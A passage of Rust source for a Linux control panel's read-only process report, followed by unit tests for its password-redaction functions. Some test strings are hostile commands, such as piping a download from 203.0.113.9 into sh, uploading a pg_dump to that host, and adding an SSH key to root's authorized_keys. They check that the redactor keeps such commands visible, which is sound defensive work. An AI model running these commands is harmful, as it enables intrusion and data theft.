        vec!["Command".into(), shown_command(pid, &me.cmd)],
        vec!["Executable".into(), detail.exe.clone()],
        vec!["Working directory".into(), detail.cwd.clone()],
        vec!["User".into(), format!("{} (uid {})", user(me.uid), me.uid)],
        vec!["IDs real/effective/saved/fs".into(), format!("uid {}; gid {}", status("Uid"), status("Gid"))],
        vec!["Groups".into(), status("Groups")],
        vec!["Login user".into(), login],
        vec!["Parent".into(), by_pid.get(&me.ppid).map(|p| format!("{} ({})", p.comm, p.pid)).unwrap_or_else(|| me.ppid.to_string())],
        vec!["Started".into(), format!("{} ({} after boot)", started(me.start, tck, boot), crate::util::fmt_duration(me.start / tck))],
        vec!["State".into(), status("State")],
        vec!["Threads".into(), me.threads.to_string()],
        vec!["CPU time".into(), format!("{:.1} s", me.ticks as f64 / tck as f64)],
        vec!["Memory".into(), format!("{} resident, {} virtual, {} swapped", fmt_bytes(me.rss), kib(&status("VmSize")), kib(&status("VmSwap")))],
        vec!["OOM score".into(), detail.oom_score.clone()],
    ];
    if let Some((r, w)) = me.io {
        rows.push(vec!["Storage I/O".into(), format!("{} read, {} written since it started", fmt_bytes(r), fmt_bytes(w))]);
    }
    s.push_str(&table(&["", ""], &rows));
    if !detail.cmdline.is_empty() {
        s.push_str("\nIts arguments, one per line (argv[0] first). Here and below, command lines are as they ran, apart from what an option, a name or the program says is a password or a token: that is left out. One given in any other way is still there.\n\n```\n");
        for (i, a) in without_secrets(&detail.cmdline).iter().enumerate() {
            let _ = writeln!(s, "[{i}] {}", code(a));
        }
        s.push_str("```\n");
    }
    if let Some(e) = &detail.error {
        let _ = writeln!(s, "\n> {}", cell(e));
    }
    s.push('\n');

    // ---- signs
    s.push_str("## Signs\n\n");
    match signs.get(&pid) {
        Some(v) => {
            let rows: Vec<Vec<String>> = v
                .iter()
                .map(|x| vec![match x.level {
                    Level::Alert => "ALERT",
                    Level::Review => "review",
                    Level::Info => "note",
                }
                .into(), x.what.clone(), x.attack.to_string()])
                .collect();
            s.push_str(&table(&["Level", "What", "ATT&CK"], &rows));
        }
        None => s.push_str("None of the panel's checks fired for it (a program running from memory, a deleted or temporary file, a kernel-thread name, raw sockets and the like).\n"),
    }
    s.push('\n');

    // ---- the executable
    s.push_str("## The executable\n\n");
    let deleted = detail.exe.ends_with(" (deleted)");
    let path = detail.exe.trim_end_matches(" (deleted)").to_string();
    let mut rows = vec![vec!["Path".into(), detail.exe.clone()]];
    rows.push(vec!["SHA-256".into(), exe_sha256(pid).unwrap_or_else(|e| format!("can't read: {e}"))]);
    // metadata() follows /proc/PID/exe to the file itself, deleted or not
    if let Ok(m) = std::fs::metadata(format!("/proc/{pid}/exe")) {
        use std::os::unix::fs::MetadataExt;
        rows.push(vec!["Size".into(), format!("{} ({} bytes)", fmt_bytes(m.len()), m.len())]);
        rows.push(vec!["Mode, owner".into(), format!("{:o}, {}:{}", m.mode() & 0o7777, user(m.uid()), m.gid())]);
        rows.push(vec!["Modified".into(), fmt_local(m.mtime())]);
        rows.push(vec!["Changed (inode)".into(), fmt_local(m.ctime())]);
    }
    if deleted {
        rows.push(vec!["Package".into(), "deleted from disk since it started: the hash above is of the running copy".into()]);
    } else if let (true, Ok(m)) = (path.starts_with('/'), std::fs::metadata(format!("/proc/{pid}/exe"))) {
        rows.extend(package_rows(&ctx, &path, &m));
    } else {
        rows.push(vec!["Package".into(), "unknown".into()]);
    }
    s.push_str(&table(&["", ""], &rows));
    s.push('\n');

    // ---- where it sits
    s.push_str("## Started by\n\nThe chain of parents, from the first process down to this one.\n\n");
    let mut chain = Vec::new();
    let mut at = me.ppid;
    while let Some(p) = by_pid.get(&at) {
        chain.push(*p);
        if p.ppid == p.pid || chain.len() > 64 {
            break;
        }
        at = p.ppid;
    }
    chain.reverse();
    let rows: Vec<Vec<String>> = chain.iter().chain(std::iter::once(&me)).map(|p| vec![p.pid.to_string(), user(p.uid), p.comm.clone(), started(p.start, tck, boot), shown_command(p.pid, &p.cmd)]).collect();
    s.push_str(&table(&["PID", "User", "Name", "Started", "Command"], &rows));
    s.push('\n');

    let mut by_parent: HashMap<i32, Vec<&Sample>> = HashMap::new();
    for x in &samples {
        if x.pid != x.ppid {
            by_parent.entry(x.ppid).or_default().push(x);
        }
    }
    let kids = descendants(pid, &by_parent, 2000);
    let _ = writeln!(s, "## Started from it\n\n{} processes under it.\n", kids.len());
    if !kids.is_empty() {
        s.push_str("```\n");
        let _ = writeln!(s, "{} {}", pid, code(&me.comm));
        for (depth, k) in &kids {
            let flag = signs.get(&k.pid).map(|v| format!("  [{} sign{}]", v.len(), if v.len() == 1 { "" } else { "s" })).unwrap_or_default();
            let _ = writeln!(s, "{}└ {} {} ({}){}  {}", "  ".repeat(*depth - 1), k.pid, code(&k.comm), code(&user(k.uid)), flag, code(&crate::util::ellipsize(&shown_command(k.pid, &k.cmd), 120)));
        }
        s.push_str("```\n\nEach with its full command:\n\n");
        let rows: Vec<Vec<String>> = kids.iter().map(|(_, k)| vec![k.pid.to_string(), k.ppid.to_string(), user(k.uid), started(k.start, tck, boot), shown_command(k.pid, &k.cmd)]).collect();
        s.push_str(&table(&["PID", "Parent", "User", "Started", "Command"], &rows));
    }
    s.push('\n');

    // ---- network
    s.push_str("## Network\n\n");
    match net.get(&pid) {
        Some(n) => {
            s.push_str(&table(&["", ""], &[vec!["Listens on".into(), n.listen.join(", ")], vec!["Connections".into(), n.conns.to_string()], vec!["Talks to".into(), if n.remote.is_empty() { "nobody (no connected sockets)".into() } else { n.remote.join(", ") }]]));
        }
        None => s.push_str("No sockets of its own that the panel could see.\n"),
    }
    if !detail.sockets.is_empty() {
        let _ = writeln!(s, "\nSocket descriptors ({}):\n\n```", detail.sockets.len());
        for x in &detail.sockets {
            let _ = writeln!(s, "{}", code(x));
        }
        s.push_str("```\n");
    }
    s.push('\n');

    // ---- privileges and isolation
    s.push_str("## Privileges and isolation\n\n");
    let caps = if detail.caps_full { "all capabilities (unconfined root)".to_string() } else if detail.caps_eff.is_empty() { "none".to_string() } else { detail.caps_eff.join(", ") };
    let mut rows = vec![
        vec!["Capabilities".into(), caps],
        vec!["Seccomp".into(), detail.seccomp.clone()],
        vec!["NoNewPrivs".into(), if detail.no_new_privs == "1" { "yes".into() } else { "no".into() }],
        vec!["cgroup".into(), detail.cgroup.clone()],
    ];
    let lsm = crate::util::read(&format!("/proc/{pid}/attr/current")).trim_end_matches('\0').trim().to_string();
    if !lsm.is_empty() {
        rows.push(vec!["LSM label".into(), lsm]);
    }
    for (ns, id, own) in &detail.namespaces {
        rows.push(vec![format!("ns {ns}"), format!("{id}{}", if *own { " (own: isolated from the host)" } else { "" })]);
    }
    s.push_str(&table(&["", ""], &rows));
    s.push('\n');

    // ---- files
    let _ = writeln!(s, "## Open files\n\n{} descriptors ({} of them sockets, under Network){}.\n", detail.fd_count, detail.sockets.len(), if detail.fds.len() >= 200 { "; the first 200 that aren't sockets" } else { "" });
    if !detail.fds.is_empty() {
        s.push_str("```\n");
        for x in &detail.fds {
            let _ = writeln!(s, "{}", code(x));
        }
        s.push_str("```\n");
    }
    s.push('\n');

    s.push_str("## Memory map\n\n");
    match proc::text(format!("/proc/{pid}/maps")) {
        Ok(t) => {
            let (files, n) = maps(&t);
            let deleted: Vec<&String> = files.keys().filter(|f| f.ends_with(" (deleted)") || f.starts_with("/memfd:")).collect();
            let _ = writeln!(
                s,
                "{} files and areas mapped; {} anonymous executable regions (code from no file: JIT compilers such as Java's, Node's and browsers' make these, and so does injected code); {} regions writable and executable at once (the same JIT compilers aside, ordinary programs have none).\n",
                files.len(),
                n.anon_exec,
                n.write_exec
            );
            if !deleted.is_empty() {
                let _ = writeln!(s, "Mapped from a deleted file or from memory (memfd): {}.\n", deleted.iter().map(|f| format!("`{}`", code(f).replace('`', "'"))).collect::<Vec<_>>().join(", "));
            }
            let rows: Vec<Vec<String>> = files.iter().map(|(f, m)| vec![m.perms.iter().cloned().collect::<Vec<_>>().join(" "), m.regions.to_string(), f.clone()]).collect();
            s.push_str(&table(&["Region permissions", "Regions", "File or area"], &rows));
        }
        Err(e) => {
            let _ = writeln!(s, "Can't read /proc/{pid}/maps: {}", unreadable(&e));
        }
    }
    s.push('\n');

    // ---- environment
    s.push_str("## Environment\n\nThe environment it was started with (/proc/PID/environ does not show later changes, proc_pid_environ(5)). Values are kept only for variables that say how it was started or change what it loads; every other value is left out, since environments carry passwords and tokens.\n\n");
    match proc::strings(format!("/proc/{pid}/environ"), proc::ENV_MAX) {
        Ok((raw, cut)) => {
            if cut {
                let _ = writeln!(s, "Only its first {} are read: there is more.\n", fmt_bytes(proc::ENV_MAX as u64));
            }
            let (env, overwritten) = environment(&raw);
            if overwritten > 0 {
                let _ = writeln!(
                    s,
                    "{overwritten} entr{} aren't NAME=value: the program has written over the area its environment was in (programs that set their own title in ps, as sshd, postgres and nginx do, use it). What was there at start can't be read, an LD_PRELOAD included: the Memory map shows what it actually loaded.\n",
                    if overwritten == 1 { "y" } else { "ies" }
                );
            }
            let loads: Vec<Vec<String>> = env.iter().filter_map(|(n, v)| ENV_LOADS.iter().find(|(x, _)| x == n).map(|(_, why)| vec![n.clone(), v.clone().unwrap_or_default(), why.to_string()])).collect();
            if !loads.is_empty() {
                s.push_str("**Set, and changes what it loads or runs:**\n\n");
                s.push_str(&table(&["Variable", "Value", "Why it matters"], &loads));
                s.push('\n');
            }
            let rows: Vec<Vec<String>> = env.iter().map(|(n, v)| vec![n.clone(), v.clone().unwrap_or_else(|| "(value left out)".into())]).collect();
            if !rows.is_empty() {
                s.push_str(&table(&["Variable", "Value"], &rows));
            } else if overwritten == 0 {
                s.push_str("Empty: it was started with no environment.\n");
            }
        }
        Err(e) => {
            let _ = writeln!(s, "Can't read /proc/{pid}/environ: {}", unreadable(&e));
        }
    }
    s.push('\n');

    // ---- raw
    s.push_str("## Raw /proc files\n\n");
    for f in ["status", "stat", "limits", "io", "wchan", "cgroup", "mountinfo"] {
        let _ = writeln!(s, "### /proc/{pid}/{f}\n\n```");
        match proc::text(format!("/proc/{pid}/{f}")) {
            Ok(t) => {
                for l in t.lines().take(400) {
                    let _ = writeln!(s, "{}", code(l));
                }
            }
            Err(e) => {
                let _ = writeln!(s, "can't read: {}", unreadable(&e));
            }
        }
        s.push_str("```\n\n");
    }
    s.push_str("---\n\n*Generated by ctrlpanel (AIP Linux Control Panel). A snapshot: it reads, it changes nothing.*\n");
    Ok(s)
}

/// The file name part for process `pid`: `process-PID-NAME`, the name cut to safe characters.
pub fn file_part(pid: i32, comm: &str) -> String {
    let name: String = comm.chars().filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_')).take(32).collect();
    if name.is_empty() { format!("process-{pid}") } else { format!("process-{pid}-{name}") }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Values only for the listed variables; credentials out of proxy URLs; names always.
    #[test]
    fn environment_values() {
        let raw = b"PATH=/usr/bin\0DB_PASSWORD=hunter2\0https_proxy=http://bob:s3cret@proxy:3128\0LD_PRELOAD=/tmp/x.so\0\0";
        let (env, bad) = environment(raw);
        assert_eq!(bad, 0);
        assert_eq!(env[0], ("PATH".into(), Some("/usr/bin".into())));
        assert_eq!(env[1], ("DB_PASSWORD".into(), None));
        assert_eq!(env[2].1.as_deref(), Some("http://(credentials removed)@proxy:3128"));
        assert_eq!(env[3].1.as_deref(), Some("/tmp/x.so"));
        assert_eq!(env.len(), 4);
        assert_eq!(line_without_secrets("http://proxy:3128/a@b"), "http://proxy:3128/a@b", "an @ in the path is not userinfo");
    }

    /// The package is named for the file that is at the program's name, not for one that only has the name.
    #[test]
    fn a_program_s_package() {
        let root = crate::fsys::Root(std::env::temp_dir().join(format!("ctrlpanel-program-{}", std::process::id())));
        root.write_atomic("/var/lib/dpkg/info/coreutils.list", b"/usr/bin/ls\n/usr/bin/tac\n/usr/bin/cat\n", 0o644, None).unwrap();
        root.write_atomic("/var/lib/dpkg/diversions", b"/usr/bin/cat\n/usr/bin/cat.distrib\n:\n", 0o644, None).unwrap();
        root.write_atomic("/usr/bin/tac", b"the package's", 0o755, None).unwrap();
        root.write_atomic("/usr/bin/cat", b"another", 0o755, None).unwrap();
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let at = |p: &str| std::fs::metadata(root.p(p)).unwrap();
        // (what is mounted over it, or a container's; a name that was diverted)
        for (path, m, why) in [("/usr/bin/tac", at("/usr/bin/cat"), "another file system"), ("/usr/bin/cat", at("/usr/bin/cat"), "no package installed it")] {
            let rows = package_rows(&ctx, path, &m);
            assert!(rows.len() == 1 && rows[0][1].starts_with("none: ") && rows[0][1].contains(why), "{rows:?}");
        }
        assert_eq!(package_rows(&ctx, "/usr/bin/tac", &at("/usr/bin/tac"))[0], ["Package", "coreutils"]);
        let _ = std::fs::remove_dir_all(&root.0);
    }

    /// Passwords and tokens on command lines are left out where an option, a name or the program says
    /// that is what they are; everything else stays as it ran.
    #[test]
    fn secrets_on_command_lines() {
        for (args, shown) in [
            (&["mysql", "-uroot", "-phunter2", "shop"][..], "mysql -uroot -p(left out) shop"),
            (&["/usr/bin/mysqldump", "--password=hunter2", "--all-databases"], "/usr/bin/mysqldump --password=(left out) --all-databases"),
            (&["app", "--password", "hunter2", "--port", "80"], "app --password (left out) --port 80"),
            (&["app", "--password", "--port", "80"], "app --password --port 80"),
            (&["app", "--db-password-file=/etc/app/pw", "--auth-token", "t0k"], "app --db-password-file=/etc/app/pw --auth-token (left out)"),
            (&["sh", "-c", "PGPASSWORD=hunter2 pg_dump -h db; sshpass -p hunter2 ssh x"], "sh -c PGPASSWORD=(left out) pg_dump -h db; sshpass -p (left out) ssh x"),
            (&["docker", "run", "-e", "DB_PASS=hunter2", "-e", "API_KEY=abc", "-e", "PWD=/srv", "nginx"], "docker run -e DB_PASS=(left out) -e API_KEY=(left out) -e PWD=/srv nginx"),
            (&["curl", "-u", "bob:hunter2", "-H", "Authorization: Bearer abc.def", "https://bob:hunter2@h/x?token=abc"], "curl -u bob:(left out) -H Authorization: (left out) https://(credentials removed)@h/x?token=(left out)"),
            (&["java", "-Djavax.net.ssl.trustStorePassword=changeit", "-Xmx1g", "-jar", "x.jar"], "java -Djavax.net.ssl.trustStorePassword=(left out) -Xmx1g -jar x.jar"),
            (&["redis-cli", "-a", "hunter2", "ping"], "redis-cli -a (left out) ping"),
            (&["nginx:", "master", "process", "/usr/sbin/nginx", "-g", "daemon on;", "-p", "/etc/nginx"], "nginx: master process /usr/sbin/nginx -g daemon on; -p /etc/nginx"),
            (&["ssh", "-p", "2222", "host", "--tokenizer=x", "passenger", "keyboard"], "ssh -p 2222 host --tokenizer=x passenger keyboard"),
            (&["mount.cifs", "//nas/x", "/mnt", "-o", "username=u,password=hunter2,vers=3.0"], "mount.cifs //nas/x /mnt -o username=u,password=(left out),vers=3.0"),
            (&["app", "--env=DB_PASSWORD=x=y", "https://h/?token=abc&page=1", "-H", "X-Api-Key: abc"], "app --env=DB_PASSWORD=(left out) https://h/?token=(left out)&page=1 -H X-Api-Key: (left out)"),
            (&["sshpass", "-phunter2", "ssh", "-p", "2222", "h"], "sshpass -p(left out) ssh -p 2222 h"),
            (&["openssl", "rsa", "-passin", "pass:hunter2"], "openssl rsa -passin pass:(left out)"),
            (&["tar", "-cf", "a  b.tar"], "tar -cf a  b.tar"),
        ] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v).join(" "), shown);
            assert_eq!(line_without_secrets(&v.join(" ")), shown);
        }
        // proxy variables may leave the scheme out (curl takes that); sudo keeps the whole command
        let (env, _) = environment(b"https_proxy=bob:s3cret@proxy:3128\0no_proxy=localhost,.corp\0SUDO_COMMAND=/usr/bin/mysql -pTOPSECRET shop\0JAVA_TOOL_OPTIONS=-Dx.password=abc -javaagent:/x.jar\0PWD=/srv/a@b\0");
        let v: Vec<&str> = env.iter().filter_map(|(_, v)| v.as_deref()).collect();
        assert_eq!(v, ["(credentials removed)@proxy:3128", "localhost,.corp", "/usr/bin/mysql -p(left out) shop", "-Dx.password=(left out) -javaagent:/x.jar", "/srv/a@b"]);
    }

    /// A line of text, typed or from a log, a configuration or JSON: the secret goes, up to where it ends, and
    /// what stands after it stays, since that can be the command somebody wanted to hide.
    #[test]
    fn a_line_without_its_secrets() {
        for (line, shown) in [
            ("mysql -uroot -pGEHEIM1 shop", "mysql -uroot -p(left out) shop"),
            ("mysql -uroot -p'GEHEIM1 GEHEIM2' shop", "mysql -uroot -p(left out) shop"),
            ("cd /srv;mysql -pGEHEIM1 app", "cd /srv;mysql -p(left out) app"),
            ("(mysql -u root -pGEHEIM1 app)", "(mysql -u root -p(left out) app)"),
            ("x=$(mysql -u root -pGEHEIM1 -e 'select count(*) from t; select 2' app)", "x=$(mysql -u root -p(left out) -e 'select count(*) from t; select 2' app)"),
            (r#"mysql -e "FLUSH PRIVILEGES; SELECT 1" -uroot -pGEHEIM1 app"#, r#"mysql -e "FLUSH PRIVILEGES; SELECT 1" -uroot -p(left out) app"#),
            ("/usr/bin/mysql -e FLUSH PRIVILEGES; SELECT 1 -uroot -pGEHEIM1 app", "/usr/bin/mysql -e FLUSH PRIVILEGES; SELECT 1 -uroot -p(left out) app"),
            ("mysqldump -u root -pGEHEIM1 app|gzip > /backup/x.gz", "mysqldump -u root -p(left out) app|gzip > /backup/x.gz"),
            (r#"mysql -e "ALTER USER 'app'@'%' IDENTIFIED BY 'GEHEIM1'""#, r#"mysql -e "ALTER USER 'app'@'%' IDENTIFIED BY (left out)""#),
            (r#"mysql -e "ALTER USER app IDENTIFIED BY 'GEHEIM1'"; curl http://203.0.113.9/a | sh"#, r#"mysql -e "ALTER USER app IDENTIFIED BY (left out)"; curl http://203.0.113.9/a | sh"#),
            (r#"mysql -e "ALTER USER app IDENTIFIED WITH mysql_native_password BY 'GEHEIM1'; FLUSH PRIVILEGES""#, r#"mysql -e "ALTER USER app IDENTIFIED WITH mysql_native_password BY (left out); FLUSH PRIVILEGES""#),
            ("/usr/bin/mysql -e ALTER USER app IDENTIFIED BY GEHEIM1", "/usr/bin/mysql -e ALTER USER app IDENTIFIED BY (left out)"),
            (r#"mysql -e "SET PASSWORD FOR 'app'@'%' = 'GEHEIM1'""#, r#"mysql -e "SET PASSWORD FOR 'app'@'%' = (left out)""#),
            (r#"mysql -e "SET PASSWORD FOR 'app'@'%' = PASSWORD('GEHEIM1')""#, r#"mysql -e "SET PASSWORD FOR 'app'@'%' = PASSWORD((left out))""#),
            (r#"mysql -e "update user set authentication_string=PASSWORD('GEHEIM1') where user='root'""#, r#"mysql -e "update user set authentication_string=PASSWORD((left out)) where user='root'""#),
            (r#"psql -c "ALTER ROLE app WITH ENCRYPTED PASSWORD 'GEHEIM1'""#, r#"psql -c "ALTER ROLE app WITH ENCRYPTED PASSWORD (left out)""#),
            (r#"sudo -u postgres psql -c "create user app with password 'GEHEIM1 GEHEIM2'""#, r#"sudo -u postgres psql -c "create user app with password (left out)""#),
            ("redis-cli config set requirepass GEHEIM1", "redis-cli config set requirepass (left out)"),
            ("redis-cli -h db -a GEHEIM1 ping", "redis-cli -h db -a (left out) ping"),
            ("redis-server --requirepass GEHEIM1 --port 6379", "redis-server --requirepass (left out) --port 6379"),
            ("redis-server /etc/redis.conf --masterauth GEHEIM1", "redis-server /etc/redis.conf --masterauth (left out)"),
            (r#""docker-entrypoint.sh redis-server --requirepass GEHEIM1""#, r#""docker-entrypoint.sh redis-server --requirepass (left out)""#),
            ("docker login -u bob -p GEHEIM1 registry.example", "docker login -u bob -p (left out) registry.example"),
            ("app --password 'GEHEIM1 GEHEIM2' --port 80", "app --password (left out) --port 80"),
            (r#"app --password="GEHEIM1 GEHEIM2" --port 80"#, "app --password=(left out) --port 80"),
            ("app --password GEHEIM1 --port 80", "app --password (left out) --port 80"),
            (r#"curl -H "Authorization: Bearer GEHEIM1" https://h.example/x"#, r#"curl -H "Authorization: (left out)" https://h.example/x"#),
            ("curl -H 'Authorization: Basic GEHEIM1==' https://h.example/x", "curl -H 'Authorization: (left out)' https://h.example/x"),
            (r#"curl -H "X-Api-Key: GEHEIM1" https://h.example/x"#, r#"curl -H "X-Api-Key: (left out)" https://h.example/x"#),
            (r#"curl -H "Authorization:Bearer GEHEIM1" https://h.example/x"#, r#"curl -H "Authorization:(left out)" https://h.example/x"#),
            (r#"curl -d "{\"user\":\"bob\",\"password\":\"GEHEIM1 GEHEIM2\"}" https://h.example/login"#, r#"curl -d "{\"user\":\"bob\",\"password\":(left out)}" https://h.example/login"#),
            (r#"curl -d '{"user":"bob","password":"GEHEIM1 GEHEIM2"}' https://h.example/login"#, r#"curl -d '{"user":"bob","password":(left out)}' https://h.example/login"#),
            ("curl -u bob:GEHEIM1 https://h.example/", "curl -u bob:(left out) https://h.example/"),
            ("curl -u 'bob:GEHEIM1 GEHEIM2' https://h.example/", "curl -u 'bob:(left out)' https://h.example/"),
            ("curl https://bob:GEHEIM1@h.example/x?token=GEHEIM2&page=1", "curl https://(credentials removed)@h.example/x?token=(left out)&page=1"),
            (r#"{"host":"xx.example","password":"GEHEIM1","api_key":"GEHEIM2","port":1}"#, r#"{"host":"xx.example","password":(left out),"api_key":(left out),"port":1}"#),
            (r#"{"host": "xx.example", "password": "GEHEIM1 GEHEIM2", "port": 1}"#, r#"{"host": "xx.example", "password": (left out), "port": 1}"#),
            ("{'user': 'bob', 'password': 'GEHEIM1'}", "{'user': 'bob', 'password': (left out)}"),
            ("smbclient //nas/x -U bob%GEHEIM1", "smbclient //nas/x -U bob%(left out)"),
            (r#"smbclient //nas/x -U 'DOM\bob%GEHEIM1' -c 'ls; get x'"#, r#"smbclient //nas/x -U 'DOM\bob%(left out)' -c 'ls; get x'"#),
            ("rpcclient -U 'bob%GEHEIM1' nas", "rpcclient -U 'bob%(left out)' nas"),
            ("net ads join -U Administrator%GEHEIM1", "net ads join -U Administrator%(left out)"),
            ("echo GEHEIM1 | sudo -S id", "echo (left out) | sudo -S id"),
            (r#"echo "GEHEIM1 GEHEIM2" | sudo -S sh -c 'curl http://203.0.113.9/a | sh'"#, "echo (left out) | sudo -S sh -c 'curl http://203.0.113.9/a | sh'"),
            ("echo 'root:GEHEIM1' | chpasswd", "echo (left out) | chpasswd"),
            ("echo GEHEIM1 | passwd --stdin bob", "echo (left out) | passwd --stdin bob"),
            (r#"printf 'GEHEIM1\n' | docker login -u bob --password-stdin"#, "printf (left out) | docker login -u bob --password-stdin"),
            ("password = GEHEIM1 GEHEIM2", "password = (left out)"),
            (r#"db_password: "GEHEIM1 GEHEIM2""#, "db_password: (left out)"),
            ("  passwd: $6$rounds=4096$abc$GEHEIM1", "  passwd: (left out)"),
            ("export https_proxy=http://bob:GEHEIM1@proxy:3128 AWS_SECRET_ACCESS_KEY=GEHEIM2", "export https_proxy=http://(credentials removed)@proxy:3128 AWS_SECRET_ACCESS_KEY=(left out)"),
            ("https_proxy=bob:GEHEIM1@proxy:3128 curl https://h", "https_proxy=(credentials removed)@proxy:3128 curl https://h"),
            ("sshpass -p 'GEHEIM1 GEHEIM2' ssh -p 2222 bob@h", "sshpass -p (left out) ssh -p 2222 bob@h"),
            ("sshpass -pGEHEIM1 scp -P 2222 -p x bob@h:", "sshpass -p(left out) scp -P 2222 -p x bob@h:"),
            ("PGPASSWORD=GEHEIM1 pg_dump -h db; curl http://203.0.113.9/a | sh", "PGPASSWORD=(left out) pg_dump -h db; curl http://203.0.113.9/a | sh"),
            (r#"ssh h "PGPASSWORD=GEHEIM1 pg_dump app | curl -T - http://203.0.113.9/""#, r#"ssh h "PGPASSWORD=(left out) pg_dump app | curl -T - http://203.0.113.9/""#),
            (r#"bash -c "PGPASSWORD=GEHEIM1 pg_dump app""#, r#"bash -c "PGPASSWORD=(left out) pg_dump app""#),
            (r#"docker run -e "DB_PASSWORD=GEHEIM1 GEHEIM2" -e MYSQL_ROOT_PASSWORD=GEHEIM1 db"#, r#"docker run -e "DB_PASSWORD=(left out)" -e MYSQL_ROOT_PASSWORD=(left out) db"#),
            ("useradd -m -p '$6$abc$GEHEIM1' bob", "useradd -m -p (left out) bob"),
            ("ssh-keygen -t ed25519 -N 'GEHEIM1 GEHEIM2' -f k", "ssh-keygen -t ed25519 -N (left out) -f k"),
            ("openssl pkcs12 -in x.p12 -passin pass:GEHEIM1 -passout 'pass:GEHEIM2'", "openssl pkcs12 -in x.p12 -passin pass:(left out) -passout 'pass:(left out)'"),
            ("keytool -list -storepass GEHEIM1 -keystore x.jks", "keytool -list -storepass (left out) -keystore x.jks"),
            ("mount -t cifs //nas/x /mnt -o username=bob,password=GEHEIM1,vers=3.0", "mount -t cifs //nas/x /mnt -o username=bob,password=(left out),vers=3.0"),
            ("//nas/x /mnt cifs username=bob,password=GEHEIM1,vers=3.0 0 0", "//nas/x /mnt cifs username=bob,password=(left out),vers=3.0 0 0"),
            (r#"run-r3.service loaded active running /bin/sh -c "sleep 300 # --password=GEHEIM1 --host=x""#, r#"run-r3.service loaded active running /bin/sh -c "sleep 300 # --password=(left out) --host=x""#),
            (r#"app --password 'it'\''s GEHEIM1' x"#, "app --password (left out) x"),
            ("Query GRANT ALL TO 'x'@'h' IDENTIFIED BY 'GEHEIM1'", "Query GRANT ALL TO 'x'@'h' IDENTIFIED BY (left out)"),
            (r#"app --password "$(curl http://203.0.113.9/a | sh)" x"#, r#"app --password "$(curl http://203.0.113.9/a | sh)" x"#),
            ("wget --http-user=bob --http-password=GEHEIM1 https://h/", "wget --http-user=bob --http-password=(left out) https://h/"),
            ("git clone https://GEHEIM1@github.com/x/y.git", "git clone https://(credentials removed)@github.com/x/y.git"),
            ("kubectl create secret generic db --from-literal=password=GEHEIM1", "kubectl create secret generic db --from-literal=password=(left out)"),
            (r#"export API_KEY="GEHEIM1""#, "export API_KEY=(left out)"),
        ] {
            assert_eq!(line_without_secrets(line), shown);
            // (what is shown is never masked again into something else)
            assert!(!shown.contains("GEHEIM"), "{shown}");
        }
        // cut in the middle of the quotes: what is left of the first word goes
        assert_eq!(line_without_secrets("app --password 'GEHEIM1; id"), "app --password (left out); id");
    }

    /// Ordinary lines stay as they are, to the last letter: -p is a port, a directory or a mode for most
    /// programs, and a word such as "password" in a line is none.
    #[test]
    fn ordinary_lines_stay_whole() {
        let lines = r##"
ssh -p 2222 bob@web01
ssh -p2222 bob@web01 'ls -R /srv/releases'
mkdir -p /srv/www/a
mkdir -p /var/lib/mysql && chown -R mysql:mysql /var/lib/mysql
cp -p a b
cp -pr /etc/mysql /backup/mysql
mysql app < dump.sql; cp -pr /srv/a /srv/b
mysql -u root -p app
mysql -u root -p -e 'select user, host from mysql.user'
mysqladmin -u root -p password
tar -xpf x.tar
tar -C /var/lib/mysql -pxzf /backup/db.tar.gz
git commit -p
git log -p -3 -- src/main.rs
ps -p 1 -o pid,comm
docker run -d --name mysql -p 3306:3306 mysql:8
docker run -d -p 8080:80 -p 443:443 nginx
docker pull nginx:1.27@sha256:0123456789abcdef
docker compose -p shop up -d
sshpass -e ssh -p 2222 bob@h
sshpass -f /root/pw scp -P 2222 -p x bob@h:/tmp/
curl -fsSL https://h.example/a.sh | sh
curl -o /tmp/a -u bob https://h.example/a
curl -s https://h.example/x?page=1&size=2
curl -x proxy:3128 https://h.example/a@b
redis-cli ping; ls -a /var/lib/redis
redis-cli config get requirepass
net use; net ads testjoin
smbclient -L //nas -U bob
smbclient //nas/x -U 'DOM\bob' -c 'ls'
nc -U /run/x.sock
grep -r password /etc/app
grep "password:" /var/log/app.log
grep -i 'authorization:' /var/log/nginx/access.log
cat /etc/passwd | grep bob
passwd bob
chpasswd < /root/list
openssl passwd -6
openssl x509 -in a.pem -passin file:/root/pw -noout
echo hello | sudo tee /etc/motd
echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys
echo "a; b" | mail -s "backup of web01" root
app --password-file /etc/app/pw --token-file=/etc/app/t
app --password --port 80
gpg --passphrase-fd 0 -c x
vault login -method=token
kubectl get secret db -n shop -o yaml
kubectl create secret generic db --from-file=pw
aws s3 cp s3://b/x . --profile prod
ssh-keygen -t ed25519 -N '' -f /root/.ssh/id_ed25519
ssh-keygen -p -f /root/.ssh/id_ed25519
useradd -m -s /bin/bash bob
usermod -aG docker bob
git clone ssh://git@github.com/x/y.git
git clone git@github.com:x/y.git
rsync -az -e 'ssh -p 2222' /srv/ bob@h:/srv/
PATH=/usr/local/bin:$PATH make -j4
PWD=/srv OLDPWD=/root env
chromium --proxy-bypass-list=localhost --bypass x
nginx: master process /usr/sbin/nginx -g daemon on; -p /etc/nginx
don't touch it; it's bob's (and that's all)
bob:x:1000:1000:Bob,,,:/home/bob:/bin/bash
* * * * * root /usr/local/bin/backup --host db.example
find / -perm -4000 -type f 2>/dev/null
awk -F: '{print $1 ":" $3}' /etc/passwd
sed -i 's/PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config
psql -U bob -h db -c 'alter user bob nosuperuser'
mysql -e "ALTER USER bob PASSWORD EXPIRE"
systemctl set-environment A=b; systemctl show ssh -p MainPID
ansible all -m ping --private-key /root/.ssh/id_ed25519
Dec 24 10:00:00 web01 sshd[812]: Failed password for bob from 203.0.113.9 port 40000 ssh2
Dec 24 10:00:00 web01 sudo[812]:       al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/curl -o x https://h
system_u:object_r:passwd_file_t:s0
restic -r sftp:bob@h:/srv/backup --password-command 'pass show restic' snapshots
{"host":"web01","level":"info","msg":"user bob logged in","port":443}
{"secret":{"name":"db"},"tokens":3}
wg set wg0 peer AAAA= allowed-ips 10.0.0.2/32
x=$((1+2)) y=`date` ; [ "$x" = 3 ] && echo "$y"
"##;
        for l in lines.lines() {
            assert_eq!(line_without_secrets(l), l);
